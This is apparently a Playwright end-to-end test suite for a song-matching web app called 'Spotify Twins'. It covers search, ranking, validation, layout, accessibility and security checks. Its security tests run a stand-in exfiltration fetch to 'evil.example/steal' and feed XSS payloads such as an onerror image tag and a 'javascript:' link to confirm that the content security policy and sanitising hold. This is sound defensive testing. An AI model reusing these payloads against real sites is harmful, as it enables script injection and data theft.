import json, re, sys, time, subprocess, urllib.request, hashlib, secrets, base64
from playwright.sync_api import sync_playwright

import os, tempfile
HERE = os.path.dirname(os.path.abspath(__file__)) + '/'
SC = HERE   # gas_server.js lives next to the tests
OUT = (os.environ.get('TWINS_OUT') or tempfile.mkdtemp(prefix='twins-shots-')).rstrip('/') + '/'   # screenshots go here
SITE = os.path.abspath(HERE + '..')
GS = SITE + '/apps-script/Code.gs'
MOCK, WEB = 'http://localhost:8797', 'http://localhost:8801'
API = 'https://script.google.com/macros/s/TESTDEPLOY/exec'
TEST_CFG = "window.TWINS_CONFIG={API_URL:'%s',POLL_MS:600,POLL_MAX:40};" % API

CATALOG = [("Blinding Lights", "The Weeknd", 'US'), ("Blinding Lights (Radio Edit)", "The Weeknd", 'US'),
           ("Starboy", "The Weeknd", 'US'), ("Levitating", "Dua Lipa", 'US'), ("Heat Waves", "Glass Animals", 'US'),
           ("Espresso", "Sabrina Carpenter", 'US'), ("Kanave Kanave", "Anirudh", 'IN'), ("Song Six", "Artist", 'US'),
           ("Song Seven", "Artist", 'US')]
def sid(t, a): return re.sub(r'[^a-z0-9]', '', re.sub(r'\(.*?\)', '', t.lower())) + '|' + re.sub(r'[^a-z0-9]', '', a.lower())
def key(t, a): return hashlib.sha256(sid(t, a).encode()).hexdigest()[:32]
KEY = {t: key(t, a) for t, a, _ in CATALOG}

def mock(path, body=None):
    req = urllib.request.Request(MOCK + path, data=body.encode() if body is not None else None, method='POST' if body is not None else 'GET')
    with urllib.request.urlopen(req) as r: return json.loads(r.read())
def secret(): return base64.urlsafe_b64encode(secrets.token_bytes(32)).decode().rstrip('=')
def seed(name, cc, titles, link=0):
    r = mock('/exec', json.dumps({'a': 'save', 's': secret(), 'n': name, 'c': cc, 'l': link, 'k': [KEY[t] for t in titles]}))
    assert r.get('ok'), r
    mock('/__clock?add=1000')

fails = []
def check(name, cond, extra=''):
    print(('PASS ' if cond else 'FAIL ') + name + ('' if cond else '  -> ' + str(extra)[:300]))
    if not cond: fails.append(name)

def itunes(route):
    m = re.search(r'term=([^&]*)', route.request.url); term = urllib.request.unquote(m.group(1)).lower()
    store = re.search(r'country=([A-Z]+)', route.request.url).group(1)
    res = [{"trackName": t, "artistName": a, "artworkUrl100": "https://is1-ssl.mzstatic.com/image/thumb/x/100x100bb.jpg"}
           for t, a, s in CATALOG if s == store and (term in t.lower() or term in a.lower())]
    route.fulfill(status=200, content_type='application/json', headers={'access-control-allow-origin': '*'}, body=json.dumps({"results": res}))
def api_route(route):
    data = mock('/exec', route.request.post_data or '')
    route.fulfill(status=200, content_type='application/json', headers={'access-control-allow-origin': '*'}, body=json.dumps(data))
SVG = '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10" fill="#1ed760"/></svg>'

def add_song(page, term, expect=None, idx=0):
    page.fill('#song', term)
    page.wait_for_function("t => { const o = document.querySelector('#sugs .opt .t'); return o && (!t || o.textContent.toLowerCase().includes(t.toLowerCase())); }", arg=expect)
    page.locator('#sugs .opt').nth(idx).click()
def titles(page): return page.locator('#mysongs .song .t').all_inner_texts()
def twins(page): return page.locator('#results .tw .name > :first-child').all_text_contents()

procs = [subprocess.Popen(['node', SC + 'gas_server.js', GS, '8797'], stdout=subprocess.PIPE),
         subprocess.Popen(['python3', '-m', 'http.server', '8801', '--directory', SITE], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)]
procs[0].stdout.readline(); time.sleep(0.8)
try:
    with sync_playwright() as p:
        b = p.chromium.launch(executable_path=os.environ.get('CHROME_PATH') or None, args=['--no-sandbox'])
        ctx = b.new_context(viewport={'width': 390, 'height': 844}, device_scale_factor=2, locale='en-IN',
                            permissions=['clipboard-read', 'clipboard-write'])
        ctx.add_init_script("window.__csp=[];document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.violatedDirective+' '+e.blockedURI));")
        ctx.route(WEB + '/config.js', lambda r: r.fulfill(status=200, content_type='text/javascript', body=TEST_CFG))
        ctx.route('https://script.google.com/macros/s/TESTDEPLOY/exec', api_route)
        ctx.route('https://itunes.apple.com/**', itunes)
        ctx.route('https://**.mzstatic.com/**', lambda r: r.fulfill(status=200, content_type='image/svg+xml', body=SVG))
        page = ctx.new_page()
        errors = []
        page.on('pageerror', lambda e: errors.append(str(e)))
        page.on('console', lambda m: errors.append(m.text) if m.type == 'error' else None)

        # ---------- seeded twins ----------
        seed('bob', 'IN', ['Blinding Lights', 'Starboy', 'Levitating'])
        seed('eve', 'IN', ['Levitating', 'Starboy', 'Blinding Lights'])
        seed('cara', 'US', ['Blinding Lights'])
        seed('dan', 'IN', ['Espresso'])
        seed('valid.name', 'IN', ['Blinding Lights'], link=1)

        page.goto(WEB + '/index.html')
        check('title', page.title() == 'Spotify Twins')
        check('setup banner hidden when configured', not page.locator('#setup').is_visible())
        check('country default from locale (en-IN -> IN)', page.input_value('#cc') == 'IN')
        check('country list is big + has placeholder', page.locator('#cc option').count() > 200)
        check('button label', page.inner_text('#go') == 'Find my twins')

        # ---------- CSP actually enforced ----------
        page.evaluate("var s=document.createElement('script');s.textContent='window.__inl=1';document.body.appendChild(s)")
        check('inline script blocked by CSP', page.evaluate('window.__inl') is None)
        page.evaluate("var i=new Image();i.src='https://evil.example/x.png';document.body.appendChild(i)")
        r = page.evaluate("fetch('https://evil.example/steal').then(()=>'sent').catch(()=>'blocked')")
        check('fetch to other origins blocked', r == 'blocked')
        page.wait_for_timeout(200)
        v = page.evaluate('window.__csp')
        check('CSP reported img + connect + script violations', any(x.startswith('script-src') for x in v) and any('evil.example/x.png' in x for x in v) and any('connect-src' in x for x in v), v)
        page.evaluate('window.__csp.length=0')

        # ---------- search + combobox ----------
        page.fill('#song', 'blind')
        page.wait_for_selector('#sugs .opt:not([aria-disabled="true"])')
        check('combobox expanded', page.get_attribute('#song', 'aria-expanded') == 'true')
        check('radio-edit duplicate collapsed', page.locator('#sugs .opt').count() == 1, page.locator('#sugs .opt').count())
        page.keyboard.press('ArrowDown')
        check('active option announced', page.get_attribute('#song', 'aria-activedescendant') == 'opt-0' and page.get_attribute('#opt-0', 'aria-selected') == 'true')
        page.keyboard.press('Enter')
        check('Enter adds song, list closes', titles(page) == ['Blinding Lights'] and page.get_attribute('#song', 'aria-expanded') == 'false')
        check('Enter in search never submits form', page.locator('#results .hero').count() == 0 or not page.locator('#results').is_visible())
        page.fill('#song', 'blind'); page.wait_for_selector('#sugs .opt:not([aria-disabled="true"])'); page.keyboard.press('Escape')
        check('Escape closes list', page.locator('#sugs').is_hidden())
        add_song(page, 'blind', 'Blinding')
        check('duplicate rejected, box cleared, list closed', 'already' in page.inner_text('#msg') and len(titles(page)) == 1 and page.input_value('#song') == '' and page.locator('#sugs').is_hidden())
        add_song(page, 'starboy', 'Starboy'); add_song(page, 'levit', 'Levitating')
        check('3 songs, numbered', titles(page) == ['Blinding Lights', 'Starboy', 'Levitating'] and page.locator('#mysongs .rk').all_inner_texts() == ['1', '2', '3'])
        page.fill('#song', 'kanave'); page.wait_for_function("() => document.querySelector('#sugs .opt .t') && document.querySelector('#sugs .opt .t').textContent.includes('Kanave')")
        check('local-only song found via country store fallback', 'Kanave Kanave' in page.inner_text('#sugs')); page.keyboard.press('Escape'); page.fill('#song', '')

        # ---------- reorder (keyboard) ----------
        page.click('[aria-label="Move Levitating up"]')
        check('reordered', titles(page) == ['Blinding Lights', 'Levitating', 'Starboy'], titles(page))
        check('focus stays on moved item', page.evaluate("document.activeElement.getAttribute('aria-label')") == 'Move Levitating up')
        check('first item cannot move up', page.is_disabled('[aria-label="Move Blinding Lights up"]'))

        # ---------- validation ----------
        page.click('#go')
        check('name required', 'name' in page.inner_text('#msg').lower())
        page.fill('#name', 'check www.spam.xyz'); page.click('#go')
        check('link in name rejected', 'links' in page.inner_text('#msg').lower())
        page.fill('#name', 'has space'); page.check('#link'); page.click('#go')
        check('spotify-link needs valid id', 'Spotify usernames' in page.inner_text('#msg'))
        page.uncheck('#link')
        page.screenshot(path=OUT + 'form-mobile.png', full_page=True)

        # ---------- join + results ----------
        page.fill('#name', 'arceas'); page.click('#go')
        page.wait_for_selector('#results .tw')
        check('results visible, empty state hidden', page.locator('#results').is_visible() and page.locator('#empty').is_hidden())
        check('twins ranked by closeness', twins(page)[:3] == ['bob', 'eve', 'valid.name'] or twins(page)[:2] == ['bob', 'eve'], twins(page))
        pcts = page.locator('#results .tw .pct').all_inner_texts()
        check('percent: bob 95, eve 90', pcts[:2] == ['95%', '90%'], pcts)
        check('count + label', page.inner_text('#results .big') == '4' and 'twins found' in page.inner_text('#results .bigl'), page.inner_text('#results .big'))
        check('closest badge on first', page.locator('#results .tw').first.locator('.badge').text_content() == 'Closest')
        first_pills = page.locator('#results .tw').first.locator('.pill').all_inner_texts()
        check('same-rank pill has tick, others none', first_pills[0].startswith('✓') and not first_pills[1].startswith('✓'), first_pills)
        check('self not listed', 'arceas' not in twins(page))
        check('profile link only when flagged + exact host', page.locator('#results a').count() == 1 and page.get_attribute('#results a', 'href') == 'https://open.spotify.com/user/valid.name' and 'noopener' in page.get_attribute('#results a', 'rel'))
        check('strip shows listed + label changed', 'listed as' in page.inner_text('#mine') and page.inner_text('#go') == 'Update & find twins')
        check('stored locally', mock('/__calls')['doPost'] > 0 and page.evaluate("JSON.parse(localStorage.getItem('twins.v2')).name") == 'arceas')
        page.screenshot(path=OUT + 'results-mobile.png', full_page=True)

        # ---------- country filter ----------
        page.locator('#results .chip').nth(1).click()
        page.wait_for_function("() => !document.querySelector('#results .skel')")
        check('country filter uses server + hides US', 'cara' not in twins(page) and 'bob' in twins(page) and 'in India' in page.inner_text('#results .bigl'), twins(page))
        page.locator('#results .chip').nth(0).click(); page.wait_for_function("() => !document.querySelector('#results .skel')")
        check('back to all', 'cara' in twins(page))

        # ---------- polling picks up a new twin ----------
        seed('zed', 'IN', ['Blinding Lights'])
        page.wait_for_function("() => document.querySelector('#results .list').innerText.includes('zed')", timeout=6000)
        check('polling adds zed', True)

        # ---------- share ----------
        page.click('#results >> text=Share'); page.wait_for_timeout(300)
        check('share falls back to copy', 'copied' in page.inner_text('#results .status').lower(), page.inner_text('#results .status'))

        # ---------- returning visitor (same storage) ----------
        mock('/__clock?add=10000')
        page.reload(); page.wait_for_selector('#results .tw')
        check('auto-loads twins after reload', 'bob' in twins(page) and page.inner_text('#results .big') == '5')
        check('form prefilled', page.input_value('#name') == 'arceas' and titles(page) == ['Blinding Lights', 'Levitating', 'Starboy'])
        check('listed strip + update label', 'arceas' in page.inner_text('#mine') and page.inner_text('#go') == 'Update & find twins')

        # ---------- update entry ----------
        page.click('[aria-label="Remove Starboy"]'); page.click('#go'); page.wait_for_selector('#results .tw')
        page.wait_for_timeout(300)
        rows = [r for r in mock('/__dump')[1:] if r[0] != '']
        sec = page.evaluate("JSON.parse(localStorage.getItem('twins.v2')).secret")
        mine = [r for r in rows if r[0] == 'o' + hashlib.sha256(sec.encode()).hexdigest()]
        check('update replaced my rows (2 songs)', len(mine) == 2, mine)

        # ---------- remove me (two step) ----------
        page.click('#removeMe')
        check('first tap only arms', page.inner_text('#removeMe') == 'Tap again to confirm' and len([r for r in mock('/__dump')[1:] if r[0] == mine[0][0]]) == 2)
        page.click('#removeMe'); page.wait_for_function("() => document.querySelector('#mine').hidden")
        check('removed from sheet', not any(r[0] == mine[0][0] for r in mock('/__dump')[1:]))
        check('local entry cleared, results hidden', page.evaluate("localStorage.getItem('twins.v2')") is None and page.locator('#results').is_hidden())
        check('say removed', 'Removed' in page.inner_text('#msg'))

        # ---------- just look ----------
        page.check('input[value=look]')
        check('look hides name, new label', page.locator('#nameWrap').is_hidden() and page.inner_text('#go') == 'Look up twins')
        before = len(mock('/__dump'))
        page.click('#go'); page.wait_for_selector('#results .tw')
        check('look mode finds twins but writes nothing', len(mock('/__dump')) == before and page.locator('#mine').is_hidden())
        page.screenshot(path=OUT + 'results-look.png')

        # ---------- server errors reach the user ----------
        page.check('input[value=join]'); page.fill('#name', 'second'); page.click('#go'); page.wait_for_selector('#go:not([disabled])')
        page.wait_for_timeout(300)
        page.click('#go'); page.wait_for_selector('#go:not([disabled])'); page.wait_for_timeout(200)
        check('server cooldown message shown', 'Slow down' in page.inner_text('#msg'), page.inner_text('#msg'))

        # ---------- backend down ----------
        ctx.route('https://script.google.com/macros/s/TESTDEPLOY/exec', lambda r: r.abort())
        page.click('#go'); page.wait_for_selector('#go:not([disabled])')
        check('offline/unreachable message', "reach the server" in page.inner_text('#msg') or "offline" in page.inner_text('#msg').lower(), page.inner_text('#msg'))
        ctx.route('https://script.google.com/macros/s/TESTDEPLOY/exec', api_route)

        real_errors = [e for e in errors if 'Failed to load resource' not in e and 'ERR_FAILED' not in e and 'net::' not in e and 'evil.example' not in e and 'Content Security Policy' not in e]
        check('no unexpected page errors', not real_errors, real_errors)
        check('no CSP violations in normal use', page.evaluate('window.__csp.length') == 0, page.evaluate('window.__csp'))
        check('no horizontal overflow (mobile)', page.evaluate('document.documentElement.scrollWidth <= window.innerWidth'))

        # ---------- desktop layout ----------
        mock('/__clock?add=70000')
        dctx = b.new_context(viewport={'width': 1280, 'height': 900}, device_scale_factor=1, locale='en-IN')
        dctx.route(WEB + '/config.js', lambda r: r.fulfill(status=200, content_type='text/javascript', body=TEST_CFG))
        dctx.route('https://script.google.com/macros/s/TESTDEPLOY/exec', api_route)
        dctx.route('https://itunes.apple.com/**', itunes)
        dctx.route('https://**.mzstatic.com/**', lambda r: r.fulfill(status=200, content_type='image/svg+xml', body=SVG))
        d = dctx.new_page(); d.goto(WEB + '/index.html')
        check('desktop: empty state visible beside form', d.locator('#empty').is_visible())
        for t, e in [('blind', 'Blinding'), ('starboy', 'Starboy'), ('levit', 'Levitating')]: add_song(d, t, e)
        d.fill('#name', 'desk'); d.click('#go'); d.wait_for_selector('#results .tw')
        bb1, bb2 = d.locator('.panel').first.bounding_box(), d.locator('#results .hero').bounding_box()
        check('desktop: two columns', bb2['x'] > bb1['x'] + bb1['width'] - 5, (bb1, bb2))
        check('no horizontal overflow (desktop)', d.evaluate('document.documentElement.scrollWidth <= window.innerWidth'))
        d.screenshot(path=OUT + 'results-desktop.png')
        dctx.close()

        # ---------- hostile backend response ----------
        hctx = b.new_context(viewport={'width': 390, 'height': 844}, locale='en-IN')
        hctx.add_init_script("window.__csp=[];document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.violatedDirective));")
        hctx.route(WEB + '/config.js', lambda r: r.fulfill(status=200, content_type='text/javascript', body=TEST_CFG))
        hctx.route('https://itunes.apple.com/**', itunes)
        hctx.route('https://**.mzstatic.com/**', lambda r: r.fulfill(status=200, content_type='image/svg+xml', body=SVG))
        evil = {"ok": True, "total": 999999, "twins": [
            {"n": "<img src=x onerror=__xss=1>", "c": "IN", "l": 1, "t": 1, "m": [[0, 1]], "p": 50},
            {"n": "javascript:alert(1)", "c": "IN", "l": 1, "t": 1, "m": [[0, 1]], "p": 999},
            {"n": "ok.name", "c": "ZZ", "l": 1, "t": "x", "m": [[0, 1], [7, 9], ["a", 1]], "p": "high"},
            {"n": "nomatch", "c": "IN", "l": 0, "t": 1, "m": [], "p": 10}, "garbage", None, 5,
            {"n": "x" * 500, "c": "IN", "l": 0, "t": 1, "m": [[0, 1]], "p": 1}]}
        def evil_route(route):
            body = json.loads(route.request.post_data or '{}')
            out = {"ok": True} if body.get('a') == 'save' else evil
            route.fulfill(status=200, content_type='application/json', headers={'access-control-allow-origin': '*'}, body=json.dumps(out))
        hctx.route('https://script.google.com/macros/s/TESTDEPLOY/exec', evil_route)
        h = hctx.new_page(); h.goto(WEB + '/index.html')
        add_song(h, 'blind', 'Blinding'); add_song(h, 'starboy', 'Starboy'); h.fill('#name', 'victim'); h.click('#go'); h.wait_for_selector('#results .tw')
        check('hostile: 3 sane rows survive', twins(h) == ['img src=x onerror=__xss=1', 'javascript:alert(1)', 'ok.name'], twins(h))
        check('hostile: no script ran, no javascript: links', h.evaluate('window.__xss') is None and h.locator('a[href^="javascript"]').count() == 0)
        check('hostile: only the valid id is linked', h.locator('#results a').count() == 1 and h.get_attribute('#results a', 'href') == 'https://open.spotify.com/user/ok.name')
        check('hostile: percent clamped to 0..100', h.locator('#results .tw .pct').all_inner_texts() == ['50%', '100%', '0%'], h.locator('#results .tw .pct').all_inner_texts())
        hctx.close()

        # ---------- framing guard ----------
        fp = ctx.new_page(); fp.set_content('<iframe id=f src="%s/index.html" width=400 height=300></iframe>' % WEB)
        fr = fp.frame_locator('#f'); fp.wait_for_timeout(800)
        check('framed copy refuses to run', 'own tab' in fr.locator('a').inner_text() and fr.locator('form').count() == 0)
        fp.close()

        # ---------- unconfigured page ----------
        uctx = b.new_context(viewport={'width': 390, 'height': 844})
        up = uctx.new_page(); up.goto(WEB + '/index.html')
        check('unconfigured: setup banner shown', up.locator('#setup').is_visible())
        add_song_up = up.fill('#song', 'x')
        up.fill('#name', 'tester'); up.select_option('#cc', 'IN')
        uctx.close()

        # ---------- a11y quick look + contrast ----------
        snap = page.locator('body').aria_snapshot()
        check('a11y: landmarks + labelled controls', all(w in snap for w in ['main', 'banner', 'contentinfo', 'combobox', 'radio', 'heading']), snap[:400])
        def lum(h):
            c = [int(h[i:i+2], 16) / 255 for i in (1, 3, 5)]
            c = [x / 12.92 if x <= .03928 else ((x + .055) / 1.055) ** 2.4 for x in c]; return .2126 * c[0] + .7152 * c[1] + .0722 * c[2]
        def ratio(a, b): la, lb = sorted([lum(a), lum(b)], reverse=True); return (la + .05) / (lb + .05)
        for fg, bg, name in [('#9a9a9a', '#0b0b0b', 'dim'), ('#7c7c7c', '#0b0b0b', 'faint'), ('#1ed760', '#000000', 'accent'), ('#000000', '#1ed760', 'btn'), ('#ff8a8a', '#000000', 'error'), ('#f1d98a', '#1a1505', 'banner')]:
            check('contrast >= 4.5 (%s)' % name, ratio(fg, bg) >= 4.5, round(ratio(fg, bg), 2))
        b.close()
finally:
    for pr in procs: pr.terminate()

print('\nFAILED:' if fails else '\nALL PASSED', fails or '')
sys.exit(1 if fails else 0)
